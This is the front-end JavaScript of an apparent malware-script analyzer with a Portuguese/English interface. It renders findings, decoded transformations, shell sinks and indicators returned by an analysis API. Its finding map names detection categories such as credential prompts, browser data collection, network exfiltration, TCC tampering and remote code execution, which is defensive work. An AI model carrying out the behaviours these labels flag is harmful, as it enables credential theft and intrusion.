function group(items, keyOf) { const groups = []; const index = {}; for (const item of items) { const key = keyOf(item); if (!(key in index)) { index[key] = groups.length; groups.push([]); } groups[index[key]].push(item); } return groups; }
function setStatus(key, detail = "") { statusKey = key; statusDetail = detail; status.textContent = detail ? detail + " " + t(key) : t(key); status.className = "status is-" + key; }
function updateCount() { const lines = source.value ? source.value.split("\\n").length : 0; const tag = locale === "pt" ? "pt-BR" : "en"; count.textContent = (lines ? lines.toLocaleString(tag) + " " + t("lines") + " · " : "") + source.value.length.toLocaleString(tag) + " " + t("chars"); }
function updateLanguage() {
  if (document.documentElement) document.documentElement.lang = locale === "pt" ? "pt-BR" : "en";
  if (document.querySelectorAll) document.querySelectorAll("[data-i18n]").forEach(element => { element.textContent = t(tripKey(element.getAttribute("data-i18n"))); });
  if (source.setAttribute) { source.setAttribute("placeholder", t("placeholder")); source.setAttribute("aria-label", t("sourceLabel")); language.setAttribute("aria-label", t("language")); }
  if (tripLink.setAttribute) tripLink.setAttribute("aria-label", t(trip ? "tripExit" : "tripEnter"));
  document.title = t(tripKey("title"));
  updateCount();
  setStatus(statusKey, statusDetail);
  if (currentResult && !report.hidden) renderResult(currentResult);
}
language.value = locale;
language.addEventListener("change", () => { locale = language.value === "en" ? "en" : "pt"; updateLanguage(); });
// Trip mode: the hash only turns it on, so the summary links (which change the
// hash) never end the trip; the mark, the exit button and Esc turn it off.
function tripHash() { return typeof location !== "undefined" && /^#(viagem|trip)$/.test(location.hash); }
function setTrip(on) {
  trip = on;
  const root = document.documentElement;
  if (root && root.classList) root.classList.toggle("trip", on);
  if (typeof history !== "undefined" && history.replaceState && typeof location !== "undefined") history.replaceState(null, "", on ? "#viagem" : location.pathname + location.search);
  updateLanguage();
}
tripLink.addEventListener("click", event => { if (event && event.preventDefault) event.preventDefault(); setTrip(!trip); });
document.getElementById("trip-exit").addEventListener("click", () => setTrip(false));
if (typeof window !== "undefined" && window.addEventListener) {
  window.addEventListener("hashchange", () => { if (!trip && tripHash()) setTrip(true); });
  window.addEventListener("keydown", event => { if (trip && event.key === "Escape") setTrip(false); });
}
if (tripHash()) setTrip(true);
let revision = 0;
let fileLoad = 0;
source.addEventListener("input", () => {
  revision++;
  updateCount();
  report.hidden = true; empty.hidden = false;
  document.getElementById("manifests").replaceChildren();
  document.getElementById("manifest-section").hidden = true;
  document.getElementById("sinks").replaceChildren();
  document.getElementById("sink-section").hidden = true;
  setStatus("changed");
});
source.addEventListener("keydown", event => { if ((event.metaKey || event.ctrlKey) && event.key === "Enter") { event.preventDefault(); analyze(); } });
async function loadFile(selected) {
  if (!selected) return;
  const load = ++fileLoad;
  const version = ++revision;
  report.hidden = true; empty.hidden = false;
  setStatus("loading");
  try {
    if (selected.size > 250000) throw new Error(t("tooLarge"));
    const content = new TextDecoder("utf-8", { fatal: true }).decode(await selected.arrayBuffer());
    if (load !== fileLoad || version !== revision) return;
    if (new TextEncoder().encode(JSON.stringify({ source: content })).length > 262144) throw new Error(t("limit"));
    source.value = content;
    source.dispatchEvent(new Event("input"));
    setStatus("loaded", selected.name);
  } catch (error) { if (load === fileLoad && version === revision) setStatus(error.message === t("tooLarge") ? "tooLarge" : error.message === t("limit") ? "limit" : "fileFailed"); }
}
file.addEventListener("change", () => loadFile(file.files[0]));
const panel = source.parentElement;
source.addEventListener("dragover", event => { if (event.dataTransfer && event.dataTransfer.types && event.dataTransfer.types.indexOf("Files") >= 0) { event.preventDefault(); if (panel) panel.classList.add("is-dragging"); } });
source.addEventListener("dragleave", () => { if (panel) panel.classList.remove("is-dragging"); });
source.addEventListener("drop", event => { if (panel) panel.classList.remove("is-dragging"); if (event.dataTransfer && event.dataTransfer.files && event.dataTransfer.files.length) { event.preventDefault(); loadFile(event.dataTransfer.files[0]); } });
exampleButton.addEventListener("click", () => { source.value = example; source.dispatchEvent(new Event("input")); return analyze(); });
copyButton.addEventListener("click", async () => {
  if (!currentResult || typeof navigator === "undefined" || !navigator.clipboard) return;
  const values = [];
  for (const item of currentResult.indicators) if (values.indexOf(item.value) < 0) values.push(item.value);
  try { await navigator.clipboard.writeText(values.join("\\n")); copyButton.textContent = t("copied"); setTimeout(() => { copyButton.textContent = t("copy"); }, 1600); } catch (error) { copyButton.textContent = t("copy"); }
});
const transformSection = document.getElementById("transformations-section");
document.getElementById("transform-link").addEventListener("click", () => { transformSection.open = true; });
// The sample is set at 20px lines without wrapping, so a line and column map straight to a scroll position.
function reveal(start, end) {
  source.focus(); source.setSelectionRange(start, end);
  if (typeof source.scrollTop !== "number") return;
  const before = source.value.slice(0, start).split("\\n");
  source.scrollTop = Math.max(0, (before.length - 4) * 20);
  source.scrollLeft = Math.max(0, before[before.length - 1].length * 7.5 - 80);
}
function addItem(container, title, detail, severity) {
  const item = el("div", "item");
  const heading = el("strong");
  if (severity) heading.append(el("span", "severity sev-" + severity, t(severity)));
  heading.append(document.createTextNode(title));
  item.append(heading, el("small", "", detail)); container.append(item);
  return item;
}
function showList(id, items, render) {
  const container = document.getElementById(id); container.replaceChildren();
  if (!items.length) { container.append(el("p", "none", t("none"))); return; }
  for (const item of items) render(container, item);
}
function showCandidates(items) {
  const section = document.getElementById("candidate-section");
  const container = document.getElementById("candidates");
  container.replaceChildren();
  section.hidden = !items.length;
  for (const item of items) {
    const card = el("div", "item");
    const heading = el("strong", "", L("Comando possível · execução desconhecida", "Possible command · execution unknown"));
    const value = el("pre", "", item.value);
    const detail = el("small", "", L("Definição: linha ", "Definition: line ") + item.definitionSpan.start.line + L(", coluna ", ", column ") + item.definitionSpan.start.column + L(" · loop: linha ", " · loop: line ") + item.loopSpan.start.line + L(", coluna ", ", column ") + item.loopSpan.start.column + L(" · argumento: linha ", " · argument: line ") + item.sinkSpan.start.line + L(", coluna ", ", column ") + item.sinkSpan.start.column);
    const select = el("button", "text-button", L("Ver definição na linha ", "View definition at line ") + item.definitionSpan.start.line + L(", coluna ", ", column ") + item.definitionSpan.start.column); select.type = "button";
    select.addEventListener("click", () => reveal(item.definitionSpan.start.offset, item.definitionSpan.end.offset));
    card.append(heading, value, detail, select); container.append(card);
  }
}
function showSinks(items) {
  const section = document.getElementById("sink-section");
  const container = document.getElementById("sinks");
  container.replaceChildren();
  section.hidden = !items.length;
  for (const item of items) {
    const card = el("div", "item sink");
    const proof = (item.status === "proven" ? L("comprovado", "proven") : item.status === "symbolic" ? L("simbólico", "symbolic") : L("desconhecido", "unknown")) + L(" · execução desconhecida", " · execution unknown") + (item.truncated ? L(" · truncado", " · truncated") : "");
    const select = el("button", "text-button", L("linha ", "line ") + item.span.start.line + L(", coluna ", ", column ") + item.span.start.column); select.type = "button";
    select.addEventListener("click", () => reveal(item.span.start.offset, item.span.end.offset));
    const code = el("code");
    for (const part of item.parts) code.append(part.kind === "text" ? document.createTextNode(part.value) : el("span", "dyn", "⟨" + part.expression + "⟩"));
    const pre = el("pre"); pre.append(code);
    card.append(pre, el("small", "", proof), select); container.append(card);
  }
}
function showManifests(items) {
  const section = document.getElementById("manifest-section");
  const container = document.getElementById("manifests");
  container.replaceChildren();
  section.hidden = !items.length;
  for (const [manifestIndex, manifest] of items.entries()) {
    const heading = el("div", "item");
    const title = el("strong", "", L("Manifesto ", "Manifest ") + (manifestIndex + 1) + L(" · observado no código · execução desconhecida", " · observed in code · execution unknown") + (manifest.interrupted ? L(" · prefixo interrompido", " · interrupted prefix") : ""));
    const origin = el("small", "", L("Acumulador: ", "Accumulator: ") + manifest.accumulator + L(" · início: linha ", " · start: line ") + manifest.initializerSpan.start.line + L(", coluna ", ", column ") + manifest.initializerSpan.start.column);
    heading.append(title, origin); container.append(heading);
    for (const [rowIndex, row] of manifest.rows.entries()) {
      const card = el("div", "item");
      card.append(el("strong", "", L("Linha ", "Row ") + (rowIndex + 1) + L(" · acréscimo na linha ", " · append at line ") + row.appendSpan.start.line + L(", coluna ", ", column ") + row.appendSpan.start.column));
      for (const [name, field] of [[L("Rótulo", "Label"), row.label], [L("Caminho", "Path"), row.path]]) {
        const fieldBox = el("div", "manifest-field");
        const proof = field.status === "proven" ? L("comprovado", "proven") : field.status === "symbolic" ? L("simbólico", "symbolic") : L("desconhecido", "unknown");
        const detail = el("small", "", name + " · " + proof + L(" · linha ", " · line ") + field.span.start.line + L(", coluna ", ", column ") + field.span.start.column);
        const value = el("pre", "", field.status === "proven" ? field.value : field.expression);
        fieldBox.append(detail, value);
        if (field.status !== "proven" && name === L("Caminho", "Path")) fieldBox.append(el("small", "", L("caminho dinâmico não resolvido", "unresolved dynamic path")));
        if (field.status === "symbolic") for (const fragment of field.fragments) fieldBox.append(el("small", "", L("Trecho comprovado: ", "Proven fragment: ") + fragment.value + L(" · linha ", " · line ") + fragment.span.start.line + L(", coluna ", ", column ") + fragment.span.start.column));
        const select = el("button", "text-button", L("Ver ", "View ") + name.toLowerCase() + L(" na linha ", " at line ") + field.span.start.line + L(", coluna ", ", column ") + field.span.start.column); select.type = "button";
        select.addEventListener("click", () => reveal(field.span.start.offset, field.span.end.offset));
        fieldBox.append(select); card.append(fieldBox);
      }
      container.append(card);
    }
  }
}
const kindOrder = ["original", "decoded", "shell-sink"];
function kindName(kind) { return kind === "decoded" ? L("Reconstruído", "Reconstructed") : kind === "shell-sink" ? L("Comando shell", "Shell command") : L("Original", "Original"); }
function kindsOf(list) { return kindOrder.filter(kind => list.some(item => item.sourceKind === kind)); }
function origin(item) {
  const names = (item.kinds || [item.sourceKind]).map((kind, index) => index ? kindName(kind).toLowerCase() : kindName(kind));
  const lines = item.lines || [item.span.start.line];
  return (names.length > 1 ? names.slice(0, -1).join(", ") + L(" e ", " and ") + names[names.length - 1] : names[0])
    + (lines.length > 1 ? L(" · linhas ", " · lines ") : L(" · linha ", " · line ")) + lines.join(", ");
}
// The engine reports a match in the original text, again in the reconstructed text, and again in a rendered shell
// command; show each place once. The rendered command reads best, then the reconstructed text.
function distinct(items, keyOf) {
  return group(items, keyOf).map(list => {
    const preferred = list.find(item => item.sourceKind === "shell-sink") || list.find(item => item.sourceKind === "decoded") || list[0];
    return Object.assign({}, preferred, { kinds: kindsOf(list) });
  });
}
const distinctFindings = items => distinct(items, item => item.id + "|" + item.severity + "|" + item.span.start.line);
// One row per indicator value, with every line it appears on.
const distinctIndicators = items => group(items, item => item.type + "|" + item.value).map(list => {
  const lines = [];
  for (const item of list) if (lines.indexOf(item.span.start.line) < 0) lines.push(item.span.start.line);
  lines.sort((a, b) => a - b);
  return Object.assign({}, list[0], { kinds: kindsOf(list), lines });
}).sort((a, b) => a.lines[0] - b.lines[0]);
function lineRange(line) {
  const lines = source.value.split("\\n");
  let start = 0;
  for (let index = 0; index < line - 1 && index < lines.length; index++) start += lines[index].length + 1;
  return [start, start + (lines[line - 1] || "").length];
}
const getDiagnosticCopy = () => locale === "pt" ? {
  UNRESOLVED_DYNAMIC_SHELL_ARGUMENT: ["Comando de shell parcialmente dinâmico", "Parte do comando depende de um valor que não pôde ser determinado."],
  MAX_TRANSFORM_SIZE: ["Limite de tamanho atingido", "A reconstrução foi interrompida para limitar o tamanho do resultado."],
  MAX_TRANSFORM_DEPTH: ["Limite de camadas atingido", "A reconstrução foi interrompida após o limite de camadas."],
} : {
  UNRESOLVED_DYNAMIC_SHELL_ARGUMENT: ["Partially dynamic shell command", "Part of the command depends on a value that could not be determined."],
  MAX_TRANSFORM_SIZE: ["Size limit reached", "Reconstruction stopped to limit the result size."],
  MAX_TRANSFORM_DEPTH: ["Layer limit reached", "Reconstruction stopped after reaching the layer limit."],
};
const findingKeys = { "shell-execution":"shellExecution", "credential-prompt":"credentialPrompt", "browser-collection":"browserCollection", "persistence":"persistence", "host-profiling":"profiling", "network-exfiltration":"exfiltration", "password-validation":"passwordValidation", "tcc-tampering":"tccTampering", "remote-code-execution":"remoteExecution", "detached-execution":"detachedExecution", "blockchain-lookup":"blockchainLookup" };
const indicatorKeys = { "encoded-blob":"blob", "crypto-address":"cryptoAddress" };
const techniqueKeys = { "variable-propagation":"variable", "static-fragment":"fragment" };
const findingTitle = item => findingKeys[item.id] ? t(findingKeys[item.id]) : item.title;
function findingGroups(items) { return group(items, item => item.id + "|" + item.severity).map(list => list.slice().sort((a, b) => a.span.start.line - b.span.start.line)).sort((a, b) => rankOf(b[0].severity) - rankOf(a[0].severity) || b.length - a.length); }
function showFindings(items) {
  const container = document.getElementById("findings"); container.replaceChildren();
  if (!items.length) { container.append(el("p", "none", t("none"))); return; }
  for (const occurrences of findingGroups(items)) {
    const first = occurrences[0];
    const row = el("div", "item finding");
    const heading = el("strong");
    heading.append(el("span", "severity sev-" + first.severity, t(first.severity)), document.createTextNode(findingTitle(first)));
    if (occurrences.length > 1) heading.append(el("span", "count", "×" + occurrences.length));
    row.append(heading);
    const line = item => el("small", "", origin(item) + " · " + clip(item.evidence, 160));
    for (const item of occurrences.slice(0, 3)) row.append(line(item));
    if (occurrences.length > 3) {
      const more = el("details");
      more.append(el("summary", "", t("more").replace("{n}", String(occurrences.length - 3))));
      for (const item of occurrences.slice(3)) more.append(line(item));
      row.append(more);
    }
    container.append(row);
  }
}
function showDiagnostics(items) {
  const container = document.getElementById("diagnostics"); container.replaceChildren();
  for (const occurrences of group(items, item => item.code)) {
    const first = occurrences[0];
    const copy = getDiagnosticCopy()[first.code];
    const row = addItem(container, copy ? copy[0] : first.code, first.code + " · " + (copy ? copy[1] : first.message));
    if (occurrences.length > 1) row.children[0].append(el("span", "count", "×" + occurrences.length));
    const lines = [];
    for (const item of occurrences) if (item.span && lines.indexOf(item.span.start.line) < 0) lines.push(item.span.start.line);
    lines.sort((a, b) => a - b);
    if (lines.length) row.append(el("small", "", (lines.length === 1 ? L("linha ", "line ") : L("linhas ", "lines ")) + lines.join(", ")));
  }
}
function showIndicator(container, item) {
  const row = el("div", "item indicator");
  const detail = el("small");
  detail.append(el("span", "", origin(item)), el("span", "sep", " · "), el("code", "", item.value));
  row.append(el("strong", "", t(indicatorKeys[item.type] || item.type)), detail);
  container.append(row);
}
function showVerdict(result, findings) {
  const verdict = document.getElementById("verdict");
  const detail = document.getElementById("verdict-detail");
  const groups = findingGroups(findings);
  const partial = result.partial ? " " + t("partialNote") : "";
  if (!groups.length) { verdict.textContent = t("verdictNone"); verdict.className = "verdict-title sev-none"; detail.textContent = t("verdictNoneDetail") + partial; }
  else {
    const severity = groups[0][0].severity;
    verdict.textContent = t("risk_" + severity); verdict.className = "verdict-title sev-" + severity;
    detail.textContent = groups.map(occurrences => findingTitle(occurrences[0]) + (occurrences.length > 1 ? " ×" + occurrences.length : "")).join(" · ") + "." + partial;
  }
  document.getElementById("score").textContent = "Yopo " + result.transformations.length + " × " + (result.diagnostics || []).length + " " + t("obfuscators");
}
function showMap(result, findings) {
  const map = document.getElementById("map"); map.replaceChildren();
  const text = typeof result.source === "string" ? result.source : source.value;
  const total = Math.max(1, text.split("\\n").length);
  const lanes = [
    ["mapFindings", findings.map(item => [item.span, item.severity, item.sourceKind === "decoded"])],
    ["mapTransforms", result.transformations.filter(item => item.sourceSpan).map(item => [item.sourceSpan, "decoded", false])],
    ["mapLimits", (result.diagnostics || []).filter(item => item.span).map(item => [item.span, "limit", false])],
  ].filter(lane => lane[1].length);
  if (!lanes.length) { map.append(el("p", "none", t("mapNone"))); return; }
  for (const [key, marks] of lanes) {
    const lane = el("div", "lane");
    const track = el("div", "track");
    const byLine = {};
    for (const mark of marks) { const previous = byLine[mark[0].start.line]; if (!previous || rankOf(mark[1]) > rankOf(previous[1])) byLine[mark[0].start.line] = mark; }
    for (const lineKey of Object.keys(byLine)) {
      const [span, tone, decoded] = byLine[lineKey];
      // Reconstructed offsets index the rebuilt text, but its lines match the sample's, so select the whole line.
      const [start, end] = decoded ? lineRange(span.start.line) : [span.start.offset, span.end.offset];
      const tick = el("button", "tick tone-" + tone); tick.type = "button";
      const label = t(key) + L(" · linha ", " · line ") + span.start.line;
      if (tick.setAttribute) { tick.setAttribute("aria-label", label); tick.setAttribute("title", label); }
      if (tick.style) tick.style.left = (total === 1 ? 0 : (span.start.line - 1) / (total - 1) * 100) + "%";
      tick.addEventListener("click", () => reveal(start, end));
      track.append(tick);
    }
    lane.append(el("span", "lane-label", t(key)), track);
    map.append(lane);
  }
  const axis = el("div", "axis num");
  axis.append(el("span", "", L("linha 1", "line 1")), el("span", "", L("linha ", "line ") + total));
  map.append(axis);
}
function renderResult(result) {
  const diagnostics = result.diagnostics || [];
  const findings = distinctFindings(result.findings);
  const indicators = distinctIndicators(result.indicators);
  document.getElementById("transform-count").textContent = String(result.transformations.length);
  document.getElementById("finding-count").textContent = String(findings.length);
  document.getElementById("indicator-count").textContent = String(indicators.length);
  document.getElementById("diagnostic-count").textContent = String(diagnostics.length);
  document.getElementById("reconstructed").textContent = result.reconstructedSource;
  document.getElementById("diagnostic-section").hidden = !diagnostics.length;
  copyButton.hidden = !indicators.length;
  showVerdict(result, findings);
  showMap(result, findings);
  showDiagnostics(diagnostics);
  showSinks(result.shellSinks || []);
  showCandidates(result.commandCandidates || []);
  showManifests(result.targetManifests || []);
  showList("transformations", result.transformations, (container, item) => addItem(container, t(techniqueKeys[item.technique] || item.technique), clip(item.original, 200) + " → " + clip(item.decoded, 600)));
  showFindings(findings);
  showList("indicators", indicators, showIndicator);
}
async function analyze() {
  if (!source.value.trim()) { setStatus("emptyInput"); return; }
  const version = revision;
  const body = JSON.stringify({ source: source.value });
  if (new TextEncoder().encode(body).length > 262144) { setStatus("limit"); return; }
  report.hidden = true; empty.hidden = false;
  button.disabled = true; setStatus("analyzing");
  try {
    const response = await fetch("/api/analyze", { method: "POST", headers: { "Content-Type": "application/json" }, body });
    if (!response.ok) { const error = await response.json(); throw new Error(t("failed")); }
    const result = await response.json();
    if (version !== revision) return;
    currentResult = result;
    renderResult(result);
    empty.hidden = true; report.hidden = false;
    setStatus(result.partial ? "partial" : "complete");
    if (typeof matchMedia === "function" && matchMedia("(max-width: 1000px)").matches && report.parentElement) report.parentElement.scrollIntoView({ block: "start" });
  } catch (error) { if (version === revision) setStatus("failed"); }
  finally { button.disabled = false; }
}
button.addEventListener("click", analyze);`;
